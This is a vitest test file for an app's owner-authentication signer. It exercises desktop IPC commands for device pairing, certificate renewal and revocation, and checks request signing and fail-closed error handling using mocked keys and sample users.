import { afterEach, beforeEach, describe, expect, it, vi } from "vitest"
import { computeOwnerPayloadHash, computeSha256Hex } from "@alook/shared/owner-auth"

const runtime = vi.hoisted(() => ({
  tauri: true,
  desktop: true,
  invoke: vi.fn(),
  trackAnalyticsEvent: vi.fn(),
  sessionUser: null as { id?: string; name?: string; discriminator?: string } | null,
}))

vi.mock("@alook/shared/mode", () => ({
  isTauri: () => runtime.tauri,
  isDesktop: () => runtime.desktop,
  tauriInvoke: (cmd: string, args?: Record<string, unknown>) => runtime.invoke(cmd, args),
}))

vi.mock("@/lib/analytics-foundation", () => ({
  trackAnalyticsEvent: (event: Record<string, unknown>) => runtime.trackAnalyticsEvent(event),
}))

vi.mock("@/lib/auth-session", () => ({
  authClient: {
    $store: {
      atoms: {
        session: {
          get: () => ({ data: runtime.sessionUser ? { user: runtime.sessionUser } : null }),
        },
      },
    },
  },
}))

import { buildImPolicyControlSpec, buildImPolicyUpdateSpec } from "@/hooks/community/im-policy-sign"
import {
  clearDesktopOwnerAuthCaches,
  getAccountProtectionEnabled,
  onOwnerAuthRequired,
  onOwnerTrustedDevicesChanged,
  rememberActiveOwnerUserId,
  resetOwnerStubForTest,
  setAccountProtectionEnabled,
  setActiveOwnerWsSender,
  setDesktopRole,
  withOwnerSign,
  type OwnerSignSpec,
} from "./egress-stub"
import {
  bootstrapLocalDaemonOwnerTrust,
  cancelDeviceChallengeOnDesktop,
  commitPrimaryOnDesktop,
  finishDevicePairingOnDesktop,
  getDesktopOwnerState,
  handleIncomingOwnerDeviceFrame,
  handleRemoteBotAttestFrame,
  isDesktopOwnerAuthAvailable,
  prepareDesktopPrimarySetup,
  prepareSignedHttpRequest,
  renewDeviceCertOnDesktop,
  resetOwnerSignerForTest,
  resolveCurrentOwnerHandle,
  revokeDeviceOnDesktop,
  sendDeviceApprove,
  sendDeviceChallenge,
  sendDeviceReject,
  startDevicePairingOnDesktop,
  startRemoteMachineBotApproval,
  subscribeOwnerDeviceFrames,
  syncSecondaryDesktopBotCertIfNeeded,
} from "./owner-signer"

const ROOT_PUB = "A".repeat(43)
const ROOT_ID = "K".repeat(22)
const DEV_PUB = "B".repeat(43)
const DEV_ID = "D".repeat(22)
const SIG = "S".repeat(86)
const PAKE_PT = "P".repeat(87)
const CONFIRM_TAG = "C".repeat(43)

const sampleCrl = {
  v: 1 as const,
  ownerUserId: "u_alice",
  rev: 1,
  revokedKeyIds: [],
  issuedAt: 1_750_000_000_000,
  expiresAt: 1_750_000_000_000 + 7 * 86_400_000,
  issuerKeyId: ROOT_ID,
  issuerSig: SIG,
}
const sampleCert = {
  v: 1 as const,
  ownerUserId: "u_alice",
  deviceKeyId: DEV_ID,
  devicePubKey: DEV_PUB,
  deviceLabel: "iPhone",
  allowedScopes: "all_delegatable" as const,
  issuedAt: 1_750_000_000_000,
  expiresAt: 1_751_209_600_000,
  enrolledAt: 1_750_000_000_000,
  maxLifetimeExp: 1_757_776_000_000,
  issuerKeyId: ROOT_ID,
  issuerSig: SIG,
}

async function mockEnvelope(req: { kind: string; scope?: string; machineId?: string; payload: unknown }) {
  const scope = req.kind === "message" ? "message:send" : (req.scope ?? "pii:manage")
  return {
    v: 1 as const,
    alg: "ed25519" as const,
    keyId: ROOT_ID,
    pubKey: ROOT_PUB,
    ownerUserId: "u_alice",
    ...(req.machineId ? { machineId: req.machineId } : {}),
    scope,
    nonce: "N".repeat(22),
    iat: 1_750_000_000_000,
    ...(scope === "message:send" ? {} : { exp: 1_750_000_120_000 }),
    payloadHash: await computeOwnerPayloadHash(req.payload),
    sig: SIG,
  }
}

const deleteMachineReq = (
  account?: string,
  probe?: () => Promise<{ inventory?: { rootKeyId?: string | null } } | undefined>,
) =>
  prepareSignedHttpRequest(
    "/api/community/machines/cm_1",
    withOwnerSign(
      { method: "DELETE", ...(account ? { authenticationAccount: account } : {}), body: JSON.stringify({}) },
      {
        kind: "control", scope: "machine:delete", machineId: "cm_1",
        payload: { type: "machine:delete", machineId: "cm_1" },
      },
    ),
    undefined,
    probe,
  )

async function signedPayloadHash(url: string, init: RequestInit, spec: OwnerSignSpec | null): Promise<string> {
  const res = await prepareSignedHttpRequest(url, withOwnerSign(init, spec))
  return JSON.parse(String(res?.body)).ownerAuth.payloadHash as string
}

describe("owner-signer V3 (Desktop 4-command IPC, single-IPC inventory & typed request signing)", () => {
  beforeEach(() => {
    runtime.tauri = true
    runtime.desktop = true
    runtime.invoke.mockReset()
    runtime.trackAnalyticsEvent.mockReset()
    runtime.sessionUser = { id: "u_alice", name: "gus", discriminator: "1813" }
    resetOwnerStubForTest()
    resetOwnerSignerForTest()
  })

  afterEach(() => {
    resetOwnerStubForTest()
    resetOwnerSignerForTest()
  })

  it("wraps all 4 V3 Desktop commands, supports CancelChallenge, and latches outdated shells", async () => {
    runtime.invoke.mockImplementation(async (cmd: string, args?: Record<string, unknown>) => {
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_alice",
          rootKeyId: ROOT_ID,
          rootPubKey: ROOT_PUB,
          revocationRev: 1,
          trustedDevices: [],
          revocationList: sampleCrl,
        }
      }
      if (cmd === "owner_auth_sync_local_daemon") {
        const mode = (args?.request as { mode: string }).mode
        return mode === "rebind" || mode === "enable"
          ? { status: "ready", pubKey: ROOT_PUB, keyId: ROOT_ID }
          : { status: "bootstrapped", pubKey: ROOT_PUB, keyId: ROOT_ID }
      }
      if (cmd === "owner_auth_pairing") {
        const action = (args?.request as { action: string }).action
        if (action === "startPairing") {
          return {
            status: "started",
            requestId: "req_1",
            code: "482917",
            pakeA: PAKE_PT,
            ownerRootPubKey: ROOT_PUB,
            rootKeyId: ROOT_ID,
          }
        }
        if (action === "cancelChallenge") return { status: "cancelled", cleared: true }
        if (action === "finishPairing") {
          return { status: "approved", cert: sampleCert, minRevocationRev: 1, confirmA: CONFIRM_TAG }
        }
        if (action === "renewDevice") return { cert: sampleCert, minRevocationRev: 1 }
        if (action === "revokeDevice") {
          return {
            status: "revoked",
            revocationList: sampleCrl,
            trustedDevices: [],
            revocationRev: 2,
            daemonSynced: true,
          }
        }
      }
      return null
    })

    expect(isDesktopOwnerAuthAvailable()).toBe(true)
    expect(resolveCurrentOwnerHandle("u_alice")).toBe("@gus#1813")
    runtime.sessionUser = null
    expect(resolveCurrentOwnerHandle("u_alice")).toBeUndefined()
    runtime.sessionUser = { id: "u_alice", name: "gus", discriminator: "1813" }

    const [b1, b2] = await Promise.all([
      bootstrapLocalDaemonOwnerTrust(),
      bootstrapLocalDaemonOwnerTrust(),
    ])
    expect(b1).toEqual({ status: "bootstrapped", pubKey: ROOT_PUB, keyId: ROOT_ID })
    expect(b2).toEqual(b1)
    expect(runtime.invoke).toHaveBeenCalledWith("owner_auth_sync_local_daemon", {
      request: { mode: "bootstrap", ownerHandle: "@gus#1813" },
    })

    expect(await prepareDesktopPrimarySetup("enable", "My Mac")).toEqual({
      status: "ready", pubKey: ROOT_PUB, keyId: ROOT_ID,
    })
    expect(await prepareDesktopPrimarySetup("rebind", "Mac")).toEqual({
      status: "ready", pubKey: ROOT_PUB, keyId: ROOT_ID,
    })
    expect(await commitPrimaryOnDesktop("@gus#1813")).toEqual({
      status: "bootstrapped", pubKey: ROOT_PUB, keyId: ROOT_ID,
    })
    expect((await startDevicePairingOnDesktop({
      requestId: "req_1", deviceLabel: "iPhone", requestedScopes: "all_delegatable",
    }))?.status).toBe("started")
    expect(await cancelDeviceChallengeOnDesktop("req_1")).toBe(true)
    expect((await finishDevicePairingOnDesktop({
      requestId: "req_1", devicePubKey: DEV_PUB, deviceLabel: "iPhone", pakeB: PAKE_PT, confirmB: CONFIRM_TAG,
    }))?.status).toBe("approved")
    expect((await renewDeviceCertOnDesktop({
      currentCert: sampleCert, renewPopSig: SIG, iat: 1_750_000_000_000, nonce: "N".repeat(22),
    }))?.cert.deviceKeyId).toBe(DEV_ID)
    runtime.invoke.mockRejectedValueOnce(new Error("[device_revoked] device key has been revoked"))
    await expect(renewDeviceCertOnDesktop({
      currentCert: sampleCert, renewPopSig: SIG, iat: 1_750_000_000_000, nonce: "N".repeat(22),
    })).rejects.toThrow(/\[device_revoked\]/)
    expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith(expect.objectContaining({
      name: "owner_auth.desktop_ipc", errorCode: "device_revoked",
    }))
    expect((await revokeDeviceOnDesktop(DEV_ID))?.status).toBe("revoked")

    // Verify WS responder & single frame listener + malformed frame guard
    const rejectedIds: string[] = []
    const unsub = subscribeOwnerDeviceFrames((f) => {
      if (f.type === "owner_device:reject") rejectedIds.push(f.requestId)
    })
    handleIncomingOwnerDeviceFrame({ type: "owner_device:reject", requestId: "req_cancel_1", reason: "cancelled" })
    expect(rejectedIds).toEqual(["req_cancel_1"])
    expect(sendDeviceChallenge({
      requestId: "req_1", ownerRootPubKey: ROOT_PUB, rootKeyId: ROOT_ID, pakeA: PAKE_PT,
    })).toBe(false)
    expect(sendDeviceApprove({
      requestId: "req_1", ownerRootPubKey: ROOT_PUB, cert: sampleCert, confirmA: CONFIRM_TAG,
    })).toBe(false)
    expect(sendDeviceReject({ requestId: "req_1", reason: "wrong_code", attemptsLeft: 2 })).toBe(false)
    const wsOut: unknown[] = []
    setActiveOwnerWsSender((f) => wsOut.push(f))
    expect(sendDeviceReject({ requestId: "req_1", reason: "denied" })).toBe(true)
    expect(wsOut).toHaveLength(1)
    expect(() => sendDeviceChallenge({
      requestId: "req_1", ownerRootPubKey: "bad", rootKeyId: "bad", pakeA: "bad",
    })).toThrow(/Malformed device WS frame/)
    expect(() => sendDeviceApprove({
      requestId: "req_1", ownerRootPubKey: "bad", cert: {} as typeof sampleCert,
    })).toThrow(/Malformed device WS frame/)
    setActiveOwnerWsSender(null)
    unsub()

    // Structured 0-PII errorCode telemetry on Keychain / bridge / outdated-shell errors
    runtime.invoke.mockRejectedValueOnce(new Error("[keychain_locked] macOS Keychain load failed (OSStatus -25308)"))
    expect(await getDesktopOwnerState()).toBeNull()
    expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith({
      kind: "operation", name: "owner_auth.desktop_ipc", outcome: "error", errorCode: "keychain_locked",
    })
    runtime.invoke.mockRejectedValueOnce(new Error("[bridge_unavailable] local daemon bridge target unavailable"))
    expect(await bootstrapLocalDaemonOwnerTrust()).toBeNull()
    expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith({
      kind: "operation", name: "owner_auth.desktop_ipc", outcome: "error", errorCode: "bridge_unavailable",
    })
    runtime.invoke.mockRejectedValueOnce(new Error("Command owner_auth_get_state not found"))
    expect(await getDesktopOwnerState()).toBeNull()
    expect(isDesktopOwnerAuthAvailable()).toBe(false)
    expect(runtime.trackAnalyticsEvent).toHaveBeenCalledWith({
      kind: "operation", name: "owner_auth.desktop_ipc", outcome: "error", errorCode: "outdated_native",
    })
  })

  it("signs typed deltas, multi-bot binds, single-IPC inventory, messages, and auth events", async () => {
    const signedInvEnv = await mockEnvelope({
      kind: "control",
      scope: "owner:inventory",
      payload: {
        type: "owner:inventory",
        ownerUserId: "u_alice",
        primaryDeviceLabel: "MacBook Pro",
        trustedDevices: [],
      },
    })
    runtime.invoke.mockImplementation(async (cmd: string, args?: Record<string, unknown>) => {
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_alice",
          rootKeyId: ROOT_ID,
          rootPubKey: ROOT_PUB,
          revocationRev: 1,
          trustedDevices: [],
          revocationList: sampleCrl,
          signedInventory: signedInvEnv,
        }
      }
      if (cmd === "owner_auth_sign") {
        return mockEnvelope(args?.request as { kind: string; scope?: string; machineId?: string; payload: unknown })
      }
      return null
    })
    rememberActiveOwnerUserId("u_alice")
    setAccountProtectionEnabled("u_alice", true)

    // 1. Minimal im:policy control specs
    expect(await signedPayloadHash(
      "/api/community/bots/bot_1/webhooks/wh_1/allow-sender",
      { method: "POST", body: JSON.stringify({ senderId: "Alice@Example.com" }) },
      buildImPolicyControlSpec({
        botId: "bot_1", triggerId: "wh_1", machineId: "cm_1",
        provider: "gmail", action: "allow_sender", senderId: "Alice@Example.com",
      }),
    )).toBe(await computeOwnerPayloadHash({
      type: "im:config_sync", botId: "bot_1", triggerId: "wh_1",
      provider: "gmail", action: "allow_sender", senderId: "alice@example.com",
    }))

    expect(await signedPayloadHash(
      "/api/community/bots/bot_1/webhooks/wh_1",
      { method: "PATCH", body: JSON.stringify({ enabled: false }) },
      buildImPolicyUpdateSpec({
        botId: "bot_1", triggerId: "wh_1", machineId: "cm_1", provider: "wechat",
        existing: { name: "WeChat Support", enabled: true, accessPolicy: "allowlist", allowedSenders: ["wx_1"] },
        patch: { enabled: false },
      }),
    )).toBe(await computeOwnerPayloadHash({
      type: "im:config_sync", botId: "bot_1", triggerId: "wh_1",
      provider: "wechat", action: "set_enabled", enabled: false,
    }))

    expect(await signedPayloadHash(
      "/api/community/bots/bot_1/webhooks/wh_2",
      { method: "PATCH", body: JSON.stringify({ instruction: "  New prompt  " }) },
      buildImPolicyUpdateSpec({
        botId: "bot_1", triggerId: "wh_2", machineId: "cm_1", provider: "gmail",
        existing: {
          name: "Inbox Alerts", enabled: true, accessPolicy: "allowlist",
          allowedSenders: ["boss@example.com"], instruction: "Old prompt",
          accountEmail: "owner@example.com", folderOrLabel: "INBOX",
          outboundPolicy: "approval_required", readScope: "allowed_senders",
        },
        patch: { instruction: "  New prompt  " },
      }),
    )).toBe(await computeOwnerPayloadHash({
      type: "im:config_sync", botId: "bot_1", triggerId: "wh_2", provider: "gmail", action: "upsert",
      name: "Inbox Alerts", enabled: true, accessPolicy: "allowlist", allowedSenders: ["boss@example.com"],
      instruction: "New prompt", accountEmail: "owner@example.com",
      outboundPolicy: "approval_required", readScope: "allowed_senders", folderOrLabel: "INBOX",
    }))

    // 2. Multi-bot DM creation request signs independent ownerAuthByBotId per bot
    const multiRes = await prepareSignedHttpRequest(
      "/api/community/bots/creation-requests/cr_1",
      withOwnerSign(
        { method: "PATCH", body: JSON.stringify({ decision: "approve" }) },
        {
          kind: "multi_bot_bind",
          bots: [
            { botId: "bot_a", machineId: "cm_1", name: "Alpha", description: "Helper A" },
            { botId: "bot_b", machineId: "cm_2", name: "Beta" },
          ],
        },
      ),
    )
    const multiBody = JSON.parse(String(multiRes?.body))
    expect(Object.keys(multiBody.ownerAuthByBotId).sort()).toEqual(["bot_a", "bot_b"])
    expect(multiBody.ownerAuthByBotId.bot_a.payloadHash).toBe(await computeOwnerPayloadHash({
      type: "bot:added", botId: "bot_a", name: "Alpha", description: "Helper A",
    }))

    // 3. Pre-signed PUT /owner-security/inventory passes through with 0 extra Tauri IPC calls
    runtime.invoke.mockClear()
    const preSignedInv = await prepareSignedHttpRequest("/api/community/owner-security/inventory", {
      method: "PUT",
      body: JSON.stringify({ primaryDeviceLabel: "MacBook Pro", trustedDevices: [], ownerAuth: signedInvEnv }),
    })
    expect(runtime.invoke).not.toHaveBeenCalled()
    expect(JSON.parse(String(preSignedInv?.body)).ownerAuth).toEqual(signedInvEnv)

    // Dual-signed bot delete (ownerAuth + remoteTeardownOwnerAuth)
    const delRes = await prepareSignedHttpRequest(
      "/api/community/bots/bot_1",
      withOwnerSign(
        { method: "DELETE", body: JSON.stringify({}) },
        {
          kind: "control", scope: "bot:delete", machineId: "cm_1",
          payload: { type: "bot:delete", botId: "bot_1" },
          secondaryControl: {
            field: "remoteTeardownOwnerAuth", scope: "local_clones:teardown_remote",
            payload: { type: "local_clones:teardown_remote", agentId: "bot_1" },
          },
        },
      ),
    )
    const delBody = JSON.parse(String(delRes?.body))
    expect(delBody.ownerAuth.scope).toBe("bot:delete")
    expect(delBody.remoteTeardownOwnerAuth.scope).toBe("local_clones:teardown_remote")

    // 4. Message send, forward, and fail-closed metadata edges
    const msgRes = await prepareSignedHttpRequest(
      "/api/community/channels/ch_1/messages",
      withOwnerSign(
        {
          method: "POST",
          body: JSON.stringify({ content: "hello", attachments: ["att_2", "att_1"], replyToId: "msg_parent_42" }),
        },
        {
          kind: "message", conversationRef: "/.dm/gus#1813/#583",
          replyToRef: "#42", dmRecipientHandle: "@Maia#6751",
        },
      ),
    )
    const msgBody = JSON.parse(String(msgRes?.body))
    expect(msgBody.ownerMessageAuth.envelope.scope).toBe("message:send")
    expect(msgBody.ownerMessageAuth.attachmentIds).toEqual(["att_2", "att_1"])
    expect(msgBody.ownerMessageAuth.envelope.payloadHash).toBe(await computeOwnerPayloadHash({
      type: "message:send",
      conversationRef: "/.dm/gus#1813/#583",
      dmRecipientHandle: "maia#6751",
      senderUserId: "u_alice",
      clientMsgId: msgBody.ownerMessageAuth.clientMsgId,
      textHash: await computeSha256Hex("hello"),
      attachmentIds: ["att_1", "att_2"],
      replyToRef: "#42",
    }))

    // Owner Page share binds page.id into message:send payloadHash
    const pageShareRes = await prepareSignedHttpRequest(
      "/api/community/channels/ch_1/messages",
      withOwnerSign(
        {
          method: "POST",
          body: JSON.stringify({ content: "review this doc", page: { id: "  page_doc_99  " }, nonce: "pg_nonce_1" }),
        },
        { kind: "message", conversationRef: "/Alook#5620/general", replyToRef: null },
      ),
    )
    const pageShareBody = JSON.parse(String(pageShareRes?.body))
    expect(pageShareBody.ownerMessageAuth.envelope.payloadHash).toBe(await computeOwnerPayloadHash({
      type: "message:send",
      conversationRef: "/Alook#5620/general",
      senderUserId: "u_alice",
      clientMsgId: "pg_nonce_1",
      textHash: await computeSha256Hex("review this doc"),
      attachmentIds: [],
      replyToRef: null,
      pageId: "page_doc_99",
    }))

    // Cold-boot forum opener carrying inline initialReply + attachments strips both when signing activates
    const coldForumRes = await prepareSignedHttpRequest(
      "/api/community/channels/ch_forum/messages",
      withOwnerSign(
        {
          method: "POST",
          body: JSON.stringify({
            content: "New RFC",
            attachments: ["att_forum_1"],
            nonce: "forum_1:opener",
            initialReply: { content: "Body", attachments: ["att_forum_1"], nonce: "forum_1:reply" },
          }),
        },
        { kind: "message", conversationRef: "/Alook#5620/ideas", replyToRef: null },
      ),
    )
    const coldForumBody = JSON.parse(String(coldForumRes?.body))
    expect(coldForumBody.initialReply).toBeUndefined()
    expect(coldForumBody.attachments).toBeUndefined()
    expect(coldForumBody.ownerMessageAuth.attachmentIds).toBeUndefined()
    expect(coldForumBody.ownerMessageAuth.envelope.payloadHash).toBe(await computeOwnerPayloadHash({
      type: "message:send",
      conversationRef: "/Alook#5620/ideas",
      senderUserId: "u_alice",
      clientMsgId: "forum_1:opener",
      textHash: await computeSha256Hex("New RFC"),
      attachmentIds: [],
      replyToRef: null,
    }))

    const badJsonOpts = { method: "POST", body: "{not-json", authenticationAccount: "u_alice" }
    expect(await prepareSignedHttpRequest("/api/community/channels/ch_1/messages", badJsonOpts)).toBe(badJsonOpts)

    for (const opts of [
      { method: "POST", body: JSON.stringify({ content: "hi" }), authenticationAccount: "u_alice" },
      withOwnerSign(
        { method: "POST", body: JSON.stringify({ content: "hi", replyToId: "m1" }) },
        { kind: "message", conversationRef: "/srv#1/gen" },
      ),
      withOwnerSign(
        { method: "POST", body: JSON.stringify({ content: "unbound dm" }) },
        { kind: "message", conversationRef: "/.dm/gus#1813", replyToRef: null },
      ),
    ]) {
      await expect(prepareSignedHttpRequest("/api/community/channels/ch_1/messages", opts))
        .rejects.toMatchObject({ code: "OWNER_SIGN_META_UNAVAILABLE" })
    }

    const fwdRes = await prepareSignedHttpRequest(
      "/api/community/messages/forward",
      withOwnerSign(
        {
          method: "POST",
          body: JSON.stringify({ targetChannelId: "ch_2", messageIds: ["m1", "m2", "m1"], comment: " FYI " }),
        },
        { kind: "message", conversationRef: "/Alook#5620/general" },
      ),
    )
    const fwdBody = JSON.parse(String(fwdRes?.body))
    expect(fwdBody.ownerMessageAuth.envelope.payloadHash).toBe(await computeOwnerPayloadHash({
      type: "message:forward",
      conversationRef: "/Alook#5620/general",
      senderUserId: "u_alice",
      clientMsgId: fwdBody.ownerMessageAuth.clientMsgId,
      commentHash: await computeSha256Hex("FYI"),
      sourceMessageIds: ["m1", "m2"],
    }))

    // 5. Desktop native dialog Cancel & Keychain failure fail closed (localized actionable message on keychain_locked)
    runtime.invoke.mockResolvedValueOnce(null)
    await expect(deleteMachineReq()).rejects.toMatchObject({ code: "OWNER_SIGN_CANCELLED" })
    runtime.invoke.mockRejectedValueOnce(new Error("[keychain_locked] macOS Keychain locked"))
    await expect(deleteMachineReq()).rejects.toMatchObject({
      code: "OWNER_SIGN_FAILED",
      userFacing: true,
      message: expect.stringContaining("keychain is locked"),
    })

    // 6. Unpinned & protected Web/Mobile + stale probe epoch guard + missing probe fail-closed
    runtime.tauri = false
    runtime.desktop = false
    const events: string[] = []
    const unsub = onOwnerAuthRequired((e) => events.push(`${e.kind}:${e.scope}`))
    const unpinnedRes = await prepareSignedHttpRequest(
      "/api/community/channels/ch_1/messages",
      withOwnerSign(
        {
          method: "POST",
          authenticationAccount: "u_unpinned",
          body: JSON.stringify({
            content: "hi",
            attachments: ["att_unpinned_1"],
            initialReply: { content: "body", attachments: ["att_unpinned_1"], nonce: "unp:reply" },
          }),
        },
        { kind: "message", conversationRef: "/Alook#5620/general", replyToRef: null },
      ),
      undefined,
      async () => ({ inventory: {} }),
    )
    const unpinnedBody = JSON.parse(String(unpinnedRes?.body))
    expect(unpinnedBody.ownerMessageAuth).toBeUndefined()
    expect(unpinnedBody.initialReply).toEqual({
      content: "body",
      attachments: ["att_unpinned_1"],
      nonce: "unp:reply",
    })
    expect(unpinnedBody.attachments).toEqual(["att_unpinned_1"])
    expect(events).toEqual([])
    expect(getAccountProtectionEnabled("u_unpinned")).toBe(false)

    // P1-2: stale in-flight protection probe settling after sign-out MUST NOT pollute cache
    rememberActiveOwnerUserId("u-stale")
    let resolveProbe!: (v: { inventory: { rootKeyId: string } }) => void
    let markProbeStarted!: () => void
    const probeStarted = new Promise<void>((r) => { markProbeStarted = r })
    const probePromise = new Promise<{ inventory: { rootKeyId: string } }>((r) => { resolveProbe = r })
    const reqP = deleteMachineReq("u-stale", () => {
      markProbeStarted()
      return probePromise
    }).catch((e) => e)
    await probeStarted
    clearDesktopOwnerAuthCaches()
    resolveProbe({ inventory: { rootKeyId: "A".repeat(22) } })
    await reqP
    expect(getAccountProtectionEnabled("u-stale")).toBeUndefined()

    await expect(deleteMachineReq("u-noprobe")).rejects.toMatchObject({ code: "OWNER_PROTECTION_CHECK_FAILED" })
    events.length = 0
    await expect(deleteMachineReq("u_protected", async () => ({ inventory: { rootKeyId: ROOT_ID } })))
      .rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })
    expect(events).toEqual(["control:machine:delete"])
    await expect(deleteMachineReq("u_web_null", async () => undefined))
      .rejects.toMatchObject({ code: "OWNER_PROTECTION_CHECK_FAILED" })

    // 7. Secondary Desktop, Desktop /inventory 5xx, null state, invalid sign response, outdated_native
    runtime.tauri = true
    runtime.desktop = true
    runtime.invoke.mockClear()
    setDesktopRole("u_sec_desktop", "secondary_desktop")
    await expect(deleteMachineReq("u_sec_desktop", async () => ({ inventory: { rootKeyId: ROOT_ID } })))
      .rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })
    expect(runtime.invoke).not.toHaveBeenCalled()

    await expect(deleteMachineReq("u_5xx_desktop", async () => { throw new Error("500 internal error") }))
      .rejects.toMatchObject({ code: "OWNER_PROTECTION_CHECK_FAILED" })
    unsub()

    const desktopDel = await deleteMachineReq()
    expect(JSON.parse(String(desktopDel?.body)).ownerAuth.scope).toBe("machine:delete")

    runtime.invoke.mockClear()
    const desktopOff = await deleteMachineReq("u_opt_out", async () => ({ inventory: {} }))
    expect(JSON.parse(String(desktopOff?.body)).ownerAuth).toBeUndefined()
    expect(runtime.invoke).not.toHaveBeenCalledWith("owner_auth_sign", expect.anything())

    // Null Desktop state -> secondary_desktop -> OWNER_AUTH_REQUIRED
    rememberActiveOwnerUserId("u-desk-null")
    setAccountProtectionEnabled("u-desk-null", true)
    runtime.invoke.mockResolvedValueOnce(null)
    await expect(deleteMachineReq("u-desk-null", async () => ({ inventory: { rootKeyId: ROOT_ID } })))
      .rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })

    // Invalid sign response & outdated_native on owner_auth_sign
    clearDesktopOwnerAuthCaches()
    rememberActiveOwnerUserId("u-desk-bad")
    setAccountProtectionEnabled("u-desk-bad", true)
    runtime.invoke
      .mockResolvedValueOnce({ ownerUserId: "u-desk-bad", rootKeyId: ROOT_ID, rootPubKey: ROOT_PUB, isPrimary: true })
      .mockResolvedValueOnce("not-a-record")
    await expect(deleteMachineReq("u-desk-bad", async () => ({ inventory: { rootKeyId: ROOT_ID } })))
      .rejects.toMatchObject({ code: "OWNER_SIGN_FAILED" })

    runtime.invoke.mockRejectedValueOnce({
      code: "keychain_locked",
      message: "[keychain_locked] system keychain locked",
    })
    await expect(deleteMachineReq("u-desk-bad", async () => ({ inventory: { rootKeyId: ROOT_ID } })))
      .rejects.toMatchObject({
        code: "OWNER_SIGN_FAILED",
        message: "System keychain is locked. Unlock it and try again.",
      })

    runtime.invoke.mockRejectedValueOnce(new Error("Command owner_auth_sign not found"))
    const resOutdated = await deleteMachineReq("u-desk-bad", async () => ({ inventory: { rootKeyId: ROOT_ID } }))
    expect(resOutdated).toBeDefined()
    expect(isDesktopOwnerAuthAvailable()).toBe(false)

    // V11 Own P2-2: resolveDesktopSigningRole probes /inventory even when accountProtectionEnabled is cached true
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    setAccountProtectionEnabled("u_cached_prot", true)
    runtime.invoke.mockImplementation(async (cmd: string) => {
      if (cmd === "owner_auth_get_state") {
        return {
          ownerUserId: "u_cached_prot", rootKeyId: "OTHER_LOCAL_ROOT_ID_123", rootPubKey: DEV_PUB,
          revocationRev: 0, isPrimary: false, trustedDevices: [], revocationList: sampleCrl,
        }
      }
      if (cmd === "owner_auth_sync_local_daemon") {
        return { status: "rebound", pubKey: ROOT_PUB, keyId: ROOT_ID }
      }
      throw new Error(`unexpected ipc ${cmd}`)
    })
    const probeSpy = vi.fn(async () => ({ inventory: { rootKeyId: ROOT_ID } }))
    await expect(deleteMachineReq("u_cached_prot", probeSpy)).rejects.toMatchObject({ code: "OWNER_AUTH_REQUIRED" })
    expect(probeSpy).toHaveBeenCalledTimes(1)
    expect(await bootstrapLocalDaemonOwnerTrust("@gus#1813")).toEqual({
      status: "rebound", pubKey: ROOT_PUB, keyId: ROOT_ID,
    })

    clearDesktopOwnerAuthCaches()
  })

  it("Bug #7 regression: cold-boot missing sign metadata probes protection before failing closed", async () => {
    runtime.tauri = false
    runtime.desktop = false
    resetOwnerSignerForTest()
    resetOwnerStubForTest()

    const protectedProbe = vi.fn(async () => ({ inventory: { rootKeyId: ROOT_ID } }))
    const unprotectedProbe = vi.fn(async () => ({ inventory: { rootKeyId: null } }))

    // 1. Missing conversationRef on cold-boot protected account -> probes and fails closed
    await expect(
      prepareSignedHttpRequest(
        "/api/community/channels/ch_1/messages",
        {
          method: "POST",
          authenticationAccount: "u_cold_prot_1",
          body: JSON.stringify({ content: "hello", nonce: "n1" }),
        },
        undefined,
        protectedProbe,
      ),
    ).rejects.toMatchObject({ code: "OWNER_SIGN_META_UNAVAILABLE" })
    expect(protectedProbe).toHaveBeenCalledTimes(1)

    // 2. Missing DM recipient on cold-boot protected account -> probes and fails closed
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    await expect(
      prepareSignedHttpRequest(
        "/api/community/channels/dm_1/messages",
        withOwnerSign(
          {
            method: "POST",
            authenticationAccount: "u_cold_prot_2",
            body: JSON.stringify({ content: "dm hi", nonce: "n2" }),
          },
          { kind: "message", conversationRef: "/.dm/gus#1813" },
        ),
        undefined,
        protectedProbe,
      ),
    ).rejects.toMatchObject({ code: "OWNER_SIGN_META_UNAVAILABLE" })

    // 3. Missing replyToRef on cold-boot protected account -> probes and fails closed
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    await expect(
      prepareSignedHttpRequest(
        "/api/community/channels/ch_1/messages",
        withOwnerSign(
          {
            method: "POST",
            authenticationAccount: "u_cold_prot_3",
            body: JSON.stringify({ content: "reply", replyToId: "msg_parent", nonce: "n3" }),
          },
          { kind: "message", conversationRef: "/Srv#1234/general" },
        ),
        undefined,
        protectedProbe,
      ),
    ).rejects.toMatchObject({ code: "OWNER_SIGN_META_UNAVAILABLE" })

    // 4. Cold-boot unprotected account -> probes once and returns options unsigned
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    const unsignedRes = await prepareSignedHttpRequest(
      "/api/community/channels/ch_1/messages",
      {
        method: "POST",
        authenticationAccount: "u_cold_unprot",
        body: JSON.stringify({ content: "hello", nonce: "n4" }),
      },
      undefined,
      unprotectedProbe,
    )
    expect(unprotectedProbe).toHaveBeenCalledTimes(1)
    expect(JSON.parse(String(unsignedRes?.body)).ownerMessageAuth).toBeUndefined()

    // Bug #1 signer contract: buildImPolicyControlSpec lowercases mixed-case Gmail allow_sender
    const gmAllowSpec = buildImPolicyControlSpec({
      botId: "bot_1",
      triggerId: "wh_gm_1",
      machineId: "cm_1",
      provider: "gmail",
      action: "allow_sender",
      senderId: "  Alice@Example.COM ",
    })
    expect(gmAllowSpec).toMatchObject({
      kind: "control",
      scope: "im:policy",
      machineId: "cm_1",
      payload: {
        type: "im:config_sync",
        botId: "bot_1",
        triggerId: "wh_gm_1",
        provider: "gmail",
        action: "allow_sender",
        senderId: "alice@example.com",
      },
    })
  })

  it("#11 trusts Desktop local isPrimary offline and uses persisted Web hints with localized errors", async () => {
    // 1. Main Computer Desktop cold-boot OFFLINE -> signs locally via isPrimary without failing on /inventory
    resetOwnerSignerForTest()
    resetOwnerStubForTest()
    runtime.tauri = true
    runtime.desktop = true
